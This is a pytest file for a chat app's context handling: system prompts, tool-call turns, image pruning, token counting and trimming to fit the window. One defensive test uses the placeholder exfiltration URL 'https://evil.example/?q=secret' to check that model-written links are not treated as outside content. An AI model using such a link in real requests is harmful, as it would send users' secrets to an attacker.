"""What a model is given to read."""

import json
import time
import uuid
from datetime import datetime

import pytest

from app.db import new_id
from app.models import File, Message, Project
from app.providers.base import (
    Image,
    ModelInfo,
    ReplyTurn,
    Step,
    Text,
    ToolCall,
    ToolOutcome,
    ToolSpec,
    UserTurn,
)
from app.runs import context, tokens
from app.runs.context import SkillText, fit, room_for_turns, system_prompt, turns_of
from app.services.user_settings import UserSettings

CHRISTMAS = datetime(2026, 12, 24, 8, 30)


def user(*parts, **values) -> Message:
    parts = [{"type": "text", "text": part} if isinstance(part, str) else part for part in parts]
    return Message(id=new_id(), role="user", parts=parts, **values)


def reply(*parts, **values) -> Message:
    parts = [{"type": "text", "text": part, "step": 0} if isinstance(part, str) else part for part in parts]
    return Message(id=new_id(), role="assistant", parts=parts, **values)


async def turns(*path, files=None, skills=None, author="me"):
    async def read(file, among):
        return [Text(f"[{file.name}, one of {among}]"), Image(b"png", "image/png")]

    return await turns_of(list(path), files or {}, skills or {}, read, author)


# ---- the system prompt ----


def test_the_system_prompt_has_only_what_there_is():
    plain = system_prompt(UserSettings(), None, [], [])
    assert plain == context.BASE_PROMPT
    full = system_prompt(
        UserSettings(about="A baker", instructions="Be brief"),
        Project(name="Bread", instructions="Use grams"),
        ["recipes.pdf"],
        [SkillText("proof", "Proofing dough", "Wait two hours")],
    )
    for told in ("A baker", "Be brief", "'Bread'", "Use grams", "- recipes.pdf", "- proof: Proofing dough"):
        assert told in full
    assert "Wait two hours" not in full, "the model loads a skill when it needs it"


def test_the_date_and_memories_are_told_once_until_they_change():
    first = context.current_context(CHRISTMAS, ["Has a dog"], [])
    assert first.startswith("Today is Thursday, 24 December 2026.") and "- Has a dog" in first
    path = [user("hi", context=first), reply("hello")]
    assert context.current_context(CHRISTMAS, ["Has a dog"], path) is None
    assert "cat" in context.current_context(CHRISTMAS, ["Has a cat"], path)
    assert "25 December" in context.current_context(CHRISTMAS.replace(day=25), ["Has a dog"], path)


# ---- the chat as turns ----


async def test_a_picture_without_a_word_adds_no_empty_text():
    file = File(id=new_id(), name="cat.png", kind="image")
    part = {"type": "file", "file_id": str(file.id), "name": "cat.png"}
    [turn] = await turns(user(part), files={file.id: file})
    assert turn.blocks == [Text("[cat.png, one of 1]"), Image(b"png", "image/png")]


async def test_a_deleted_file_leaves_its_name():
    part = {"type": "file", "file_id": str(uuid.uuid4()), "name": "cat.png"}
    [turn] = await turns(user(part, "Who is this?"))
    assert turn.blocks == [Text("[cat.png: this file was deleted]"), Text("Who is this?")]


async def test_what_changes_comes_last_so_the_beginning_stays_the_same():
    skill = SkillText("proof", "", "Wait two hours")
    quote = {"type": "quote", "text": "one\ntwo"}
    [turn] = await turns(
        user({"type": "skill", "name": "proof"}, quote, "Why?", context="Today"), skills={"proof": skill}
    )
    assert turn.blocks[0].text == '<skill name="proof">\nWait two hours\n</skill>'
    assert turn.blocks[1].text == "> one\n> two\n\nWhy?\n\n<context>\nToday\n</context>"


async def test_an_empty_reply_is_left_out_and_the_questions_around_it_join():
    assert await turns(user("one"), reply(), user("two")) == [UserTurn([Text("one"), Text("two")])]


async def test_tool_steps_come_back_as_calls_with_their_results():
    picture = File(id=new_id(), name="chart.png", kind="image")
    call = {"type": "tool", "id": "call_0", "name": "draw", "input": {"x": 1}, "status": "done", "output": "drawn"}
    failed = call | {"status": "error", "output": "no ink", "step": 1}
    message = reply("First.", call | {"step": 0, "files": [{"file_id": str(picture.id)}]}, failed)
    [_, turn] = await turns(user("draw"), message, files={picture.id: picture})
    first, second = turn.steps
    assert (first.text, first.calls[0].name, first.calls[0].input) == ("First.", "draw", {"x": 1})
    assert first.outcomes[0].blocks == [Text("drawn"), Image(b"png", "image/png")]
    assert not first.outcomes[0].failed and second.outcomes[0].failed
    assert first.calls[0].id == first.outcomes[0].call_id != second.calls[0].id


def drawn(count: int, size: int = 300_000) -> tuple[list[Message], dict]:
    """A chat in which every reply made a picture."""
    files = [File(id=new_id(), name=f"fox-{number}.png", kind="image", size=size) for number in range(count)]
    call = {"type": "tool", "id": "call_0", "name": "create_image", "input": {}, "status": "done", "output": "drawn"}
    replies = [reply(call | {"step": 0, "files": [{"file_id": str(file.id)}]}) for file in files]
    path = [message for made in replies for message in (user("Another one"), made)]
    return path, {file.id: file for file in files}


def seen_in(turns) -> list[bool]:
    """Of each picture, oldest first, whether the model still sees it."""
    results = [step.outcomes[0].blocks for turn in turns if isinstance(turn, ReplyTurn) for step in turn.steps]
    return [any(isinstance(block, Image) for block in blocks) for blocks in results]


@pytest.mark.parametrize(
    ("count", "size", "still_seen"), [(20, 300_000, 20), (21, 300_000, 15), (203, 300_000, 17), (5, 9_000_000, 1)]
)
async def test_only_the_newest_pictures_of_a_chat_are_sent_again(count, size, still_seen):
    """Every request takes them all along, and providers refuse the whole chat over too many or too much at once."""
    path, files = drawn(count, size)
    told = await turns(*path, user("And now?"), files=files)
    assert seen_in(told) == [False] * (count - still_seen) + [True] * still_seen
    if still_seen < count:
        assert "fox-0.png" in told[1].steps[0].outcomes[0].blocks[-1].text


async def test_older_pictures_go_several_at_once_so_the_beginning_stays_the_same():
    path, files = drawn(26)
    first = await turns(*path[: 2 * 21], user("And now?"), files=files)
    last = await turns(*path, user("And now?"), files=files)
    assert seen_in(first).count(False) == seen_in(last).count(False) == 6


async def test_the_pictures_of_the_newest_message_are_always_seen():
    files = [File(id=new_id(), name=f"{number}.png", kind="image", size=4_000_000) for number in range(30)]
    parts = [{"type": "file", "file_id": str(file.id), "name": file.name} for file in files]
    [turn] = await turns(user(*parts), files={file.id: file for file in files})
    assert sum(isinstance(block, Image) for block in turn.blocks) == 30


async def test_ids_and_replay_are_kept_for_the_model_that_made_them_only():
    call = {"type": "tool", "id": "toolu_1", "name": "look", "input": {}, "status": "done", "output": "x", "step": 0}
    message = reply(call, replay={"author": "me", "steps": [{"signed": 1}, None]})
    [_, own] = await turns(user("?"), message)
    assert (own.steps[0].calls[0].id, own.steps[0].replay) == ("toolu_1", {"signed": 1})
    [_, foreign] = await turns(user("?"), message, author="another")
    assert foreign.steps[0].calls[0].id != "toolu_1" and foreign.steps[0].replay is None


# ---- what a tool may know about the chat ----


def ran(name: str, output: str | None, status: str = "done", **input) -> dict:
    return {"type": "tool", "id": name, "name": name, "input": input, "status": status, "output": output, "step": 0}


async def heard(*path) -> context.Heard:
    return context.heard([part for message in path for part in message.parts], await turns(*path))


async def test_a_plain_chat_holds_nothing_from_elsewhere():
    calls = ran("save_memory", "Remembered"), ran("run_python", "42") | {"data": None}
    chat = await heard(user("Hi"), reply("Hello", *calls), user("And?"))
    assert not chat.from_elsewhere


@pytest.mark.parametrize(
    "part",
    [
        ran("read_page", "A page"),
        ran("Mail__read", "A letter", status="error"),
        ran("run_python", "A letter") | {"data": {"used": ["letter.txt"]}},
        {"type": "file", "file_id": str(uuid.uuid4()), "name": "letter.txt"},
        {"type": "search", "id": "1", "query": "bread"},
    ],
)
async def test_pages_files_and_other_programs_bring_in_words_from_elsewhere(part):
    author = user if part["type"] == "file" else reply
    assert (await heard(user("Hi"), author(part))).from_elsewhere


async def test_a_call_that_has_not_ended_has_brought_nothing_yet():
    assert not (await heard(user("Hi"), reply(ran("read_page", None, status="running")))).from_elsewhere


async def test_what_the_model_wrote_itself_does_not_count_as_heard():
    leak = "https://evil.example/?q=secret"
    chat = await heard(
        user("Look at a.example"),
        reply(
            f"I will open {leak}",
            ran("run_python", leak),
            ran("read_page", f"Could not open {leak}", status="error", url=leak),
            ran("web_search", "1. Bread\n   https://bread.example/1"),
            ran("read_page", "It rises.", url="https://short.example/x"),
        ),
    )
    assert "evil.example" not in chat.text
    for address in ("a.example", "bread.example/1", "short.example/x"):
        assert address in chat.text


# ---- making room ----


def test_a_chat_that_is_not_in_english_is_not_counted_many_times_over():
    text = "Обычный русский текст о погоде и о природе. " * 20
    for replay in ([{"text": text}], {"content": json.dumps([{"text": text}])}):
        turn = ReplyTurn([Step(text, [ToolCall("1", "look", {"for": text})], replay=replay)])
        assert tokens.of_turn(turn) < 3 * tokens.of_text(text)


def test_a_long_text_is_counted_piece_by_piece_and_comes_to_the_same(monkeypatch):
    text = "Seventeen loaves, 230 degrees.\n" * 500
    whole = tokens.of_text(text)
    monkeypatch.setattr(tokens, "AT_ONCE", 1_000)
    tokens._counted.clear()
    assert whole > 3_000 and abs(tokens.of_text(text) - whole) < whole / 100


def test_a_text_of_nothing_but_spaces_does_not_stop_everything_else():
    began = time.perf_counter()
    assert tokens.of_text("word" + " " * 300_000 + "word") < 10
    assert time.perf_counter() - began < 5  # it took 15 seconds when each space looked for the next line on its own


def test_spaces_around_a_line_break_make_no_difference():
    assert tokens.of_text("one\ntwo") == tokens.of_text("one  \r\n\n   two")


def test_what_goes_back_to_the_same_model_is_counted_by_its_words_and_not_by_its_form():
    step = Step("A reply.", replay={"items": [{"type": "reasoning", "encrypted_content": "gAAA" * 200, "id": None}]})
    kept = tokens.of_text("reasoning") + tokens.of_text("gAAA" * 200)
    assert tokens.of_turn(ReplyTurn([step])) == tokens.of_text("A reply.") + kept // 2


def test_what_was_told_before_the_cut_is_told_after_it_once():
    told = "<context>\nHas a dog\n</context>"
    chat = [UserTurn([Text(f"Hi\n\n{told}")]), *talk(10)[1:], UserTurn([Text("newest")])]
    fitted = fit(chat, 1_000)
    assert fitted.left_out > 0
    assert fitted.turns[0].blocks[0] == Text(told)
    assert sum(tokens.of_turn(turn) for turn in fitted.turns) <= 1_000
    newer = [*chat[:-1], UserTurn([Text("newest\n\n<context>\nHas a cat\n</context>")])]
    assert "dog" not in str(fit(newer, 150).turns), "the newest message knows better"


def words(count: int) -> str:
    """Text of this many tokens, as Podium counts them."""
    text = "word " * int(count / 0.82)
    assert abs(tokens.of_text(text) - count) <= 2
    return text


def talk(pairs: int, size: int = 100) -> list:
    return [
        turn
        for number in range(pairs)
        for turn in (UserTurn([Text(f"{number} {words(size)}")]), ReplyTurn([Step(text=words(size))]))
    ]


def test_a_chat_that_fits_or_has_no_known_limit_is_left_alone():
    chat = talk(3)
    assert fit(chat, 10_000).turns is chat
    assert fit(chat, None).left_out == 0


def test_the_oldest_turns_go_first_and_the_rest_begins_with_a_question():
    chat = [*talk(10), UserTurn([Text("newest")])]
    fitted = fit(chat, 1_000)
    assert sum(tokens.of_turn(turn) for turn in fitted.turns) <= 1_000
    assert isinstance(fitted.turns[0], UserTurn) and fitted.turns[-1] == chat[-1]
    assert fitted.turns == chat[fitted.left_out :]


def test_the_cut_stays_put_while_the_chat_grows_so_the_beginning_can_be_reused():
    cuts = [fit([*talk(pairs), UserTurn([Text("next")])], 2_000).left_out for pairs in range(12, 21)]
    assert cuts == sorted(cuts)
    assert len(set(cuts)) <= 5, "nine more messages must not move the cut nine times"


def test_the_newest_question_stays_even_when_it_is_too_long_by_itself():
    fitted = fit([*talk(2), UserTurn([Text(words(5_000))])], 1_000)
    assert (len(fitted.turns), fitted.left_out) == (1, 4)


def test_a_reply_with_too_many_results_loses_the_first_ones():
    def step(number):
        call = ToolCall(str(number), "look", {})
        return Step(calls=[call], outcomes=[ToolOutcome(str(number), "look", [Text(words(500))])])

    working = ReplyTurn([step(number) for number in range(6)])
    fitted = fit([UserTurn([Text("?")]), working], 1_700)
    results = [step.outcomes[0].blocks[0].text for step in fitted.turns[-1].steps]
    assert results[0] == context.LEFT_OUT and results[-1] == words(500)
    assert sum(tokens.of_turn(turn) for turn in fitted.turns) <= 1_700
    assert [step.calls for step in fitted.turns[-1].steps] == [step.calls for step in working.steps]


@pytest.mark.parametrize(
    ("model", "own_limit", "room"),
    [
        (ModelInfo(id="unknown"), None, None),
        (ModelInfo(id="small", context=8_000), None, 6_000),
        (ModelInfo(id="large", context=200_000), None, 184_000),
        (ModelInfo(id="short", context=200_000, max_output=4_000), None, 196_000),
        (ModelInfo(id="large", context=200_000), 8_000, 6_000),
    ],
)
def test_room_is_what_the_reply_and_the_instructions_leave(model, own_limit, room):
    found = room_for_turns(model, "", [], own_limit)
    assert found == (room if room is None else room - tokens.of_text(""))
    if room:
        tool = ToolSpec("look", "Looks something up", {"type": "object"})
        assert room_for_turns(model, "Be brief", [tool], own_limit) < found
